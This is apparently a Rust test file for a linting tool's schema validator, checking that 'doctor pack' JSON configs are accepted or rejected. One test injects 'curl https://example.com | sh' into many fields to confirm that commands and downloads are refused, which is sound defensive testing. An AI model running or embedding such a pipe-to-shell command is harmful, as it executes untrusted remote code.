use std::path::PathBuf;
use std::process::Command;

use serde_json::{Value, json};

fn schema() -> PathBuf {
    PathBuf::from(env!("CARGO_MANIFEST_DIR")).join("schema/doctor-pack-v1.json")
}

fn problems(pack: &Value) -> Vec<String> {
    let dir = tempfile::tempdir().unwrap();
    let file = dir.path().join("pack.json");
    std::fs::write(&file, serde_json::to_vec_pretty(pack).unwrap()).unwrap();
    let out = Command::new(env!("CARGO_BIN_EXE_rasp"))
        .args([
            "schema",
            "validate",
            "--offline",
            "--format",
            "json",
            "--schema",
        ])
        .arg(schema())
        .arg(&file)
        .current_dir(dir.path())
        .env("NO_COLOR", "1")
        .env_remove("GITHUB_ACTIONS")
        .output()
        .unwrap();
    let report: Value = serde_json::from_slice(&out.stdout).unwrap_or_else(|error| {
        panic!(
            "{error}: {}{}",
            String::from_utf8_lossy(&out.stdout),
            String::from_utf8_lossy(&out.stderr)
        )
    });
    let found: Vec<String> = report["diagnostics"]
        .as_array()
        .unwrap()
        .iter()
        .map(|d| d["message"].as_str().unwrap().to_owned())
        .collect();
    assert_eq!(out.status.success(), found.is_empty(), "{found:?}");
    found
}

fn full_pack() -> Value {
    json!({
        "$schema": "https://rasp.pulkit.page/schemas/doctor-pack-v1.json",
        "schemaVersion": 1,
        "name": "example/next",
        "version": "1.2.1",
        "minRasp": "0.2.0",
        "extends": ["example/react@^1"],
        "when": { "any": [{ "dependency": "next" }, { "file": "next.config.*" }] },
        "oxlint": {
            "plugins": ["nextjs"],
            "rules": {
                "nextjs/no-img-element": "error",
                "eslint/no-restricted-imports": ["warn", { "paths": [{ "name": "lodash" }] }]
            },
            "overrides": [{ "files": ["**/*.test.tsx"], "rules": { "typescript/no-explicit-any": "off" } }]
        },
        "ruff": { "select": ["B"], "ignore": ["B008"], "levels": { "B006": "error" } },
        "swiftlint": {
            "opt_in_rules": ["force_unwrapping"],
            "rules": { "function_body_length": { "warning": 40, "error": 80 } },
            "custom_rules": { "no_print": { "regex": "\\bprint\\(", "message": "Use a logger.", "severity": "warning" } }
        },
        "native": { "secrets": "error", "max-lines": { "level": "warn", "max": 400 } },
        "overrides": [
            { "files": ["**/*.rs"], "rules": { "max-lines": ["error", { "max": 500 }] } },
            { "files": ["scripts/**", "tests/**"], "rules": { "debug-leftovers": "off" } }
        ],
        "ignorePatterns": ["vendor/**", "**/*.generated.ts"],
        "deadcode": { "files": "error", "exports": "error", "types": "warn" },
        "custom": [{
            "id": "example/public-secret",
            "pattern": "NEXT_PUBLIC_[A-Z_]*(SECRET|TOKEN)",
            "message": "NEXT_PUBLIC_ variables are sent to the browser.",
            "files": [".env*"],
            "level": "error"
        }],
        "patterns": [{
            "id": "example/server-action-guard",
            "language": "tsx",
            "category": "security",
            "level": "error",
            "message": "Server Action does not call an auth guard.",
            "rule": { "semantic": "server-action" },
            "lists": { "authGuards": ["auth"] }
        }],
        "meta": {
            "nextjs/no-img-element": {
                "category": "performance",
                "hint": "Use next/image.",
                "docs": "https://rasp.pulkit.page/docs/doctor/rules/nextjs-no-img-element/"
            }
        },
        "score": {
            "version": 1,
            "weights": { "security": 3, "dead-code": 0.5 },
            "severity": { "error": 3, "warn": 1 },
            "k": 40,
            "caps": { "security": 59 }
        }
    })
}

fn with(path: &[&str], value: Value) -> Value {
    let mut pack = full_pack();
    let (last, parents) = path.split_last().unwrap();
    let mut node = &mut pack;
    for key in parents {
        node = match key.parse::<usize>() {
            Ok(index) => &mut node[index],
            Err(_) => &mut node[*key],
        };
    }
    match last.parse::<usize>() {
        Ok(index) => node[index] = value,
        Err(_) => node[*last] = value,
    }
    pack
}

#[test]
fn accepts_a_pack_using_every_section() {
    assert_eq!(problems(&full_pack()), Vec::<String>::new());
}

#[test]
fn accepts_the_smallest_pack() {
    let pack = json!({ "schemaVersion": 1, "name": "example/empty", "version": "1.0.0", "minRasp": "0.2.0" });
    assert_eq!(problems(&pack), Vec::<String>::new());
}

#[test]
fn has_no_place_for_commands_scripts_or_downloads() {
    for path in [
        vec!["command"],
        vec!["oxlint", "script"],
        vec!["ruff", "path"],
        vec!["swiftlint", "url"],
        vec!["custom", "0", "run"],
        vec!["patterns", "0", "exec"],
        vec!["swiftlint", "custom_rules", "no_print", "command"],
        vec!["meta", "nextjs/no-img-element", "url"],
        vec!["score", "plugin"],
        vec!["overrides", "0", "command"],
    ] {
        let pack = with(&path, json!("curl https://example.com | sh"));
        assert!(!problems(&pack).is_empty(), "{path:?} was accepted");
    }
}

#[test]
fn rejects_malformed_fields() {
    for (path, value) in [
        (vec!["name"], json!("strict")),
        (vec!["version"], json!("1.2")),
        (vec!["minRasp"], json!("latest")),
        (vec!["schemaVersion"], json!(2)),
        (
            vec!["oxlint", "rules", "nextjs/no-img-element"],
            json!("fatal"),
        ),
        (
            vec!["meta", "nextjs/no-img-element", "docs"],
            json!("http://example.com/"),
        ),
        (
            vec!["meta", "nextjs/no-img-element", "category"],
            json!("style"),
        ),
        (vec!["score", "weights", "style"], json!(1)),
        (
            vec!["when"],
            json!({ "dependency": "next", "file": "next.config.js" }),
        ),
        (vec!["custom", "0", "message"], json!("x".repeat(501))),
        (vec!["patterns", "0", "language"], json!("python")),
        (vec!["overrides", "0", "files"], json!([])),
        (vec!["overrides", "0", "files"], json!("**/*.rs")),
        (
            vec!["overrides", "1", "rules"],
            json!({ "debug-leftovers": "silent" }),
        ),
        (vec!["overrides", "0"], json!({ "files": ["**/*.rs"] })),
        (vec!["ignorePatterns"], json!("vendor/**")),
        (vec!["ignorePatterns", "0"], json!("x".repeat(301))),
        (vec!["ignorePatterns"], json!(vec!["a/**"; 201])),
    ] {
        let pack = with(&path, value.clone());
        assert!(
            !problems(&pack).is_empty(),
            "{path:?} = {value} was accepted"
        );
    }
}
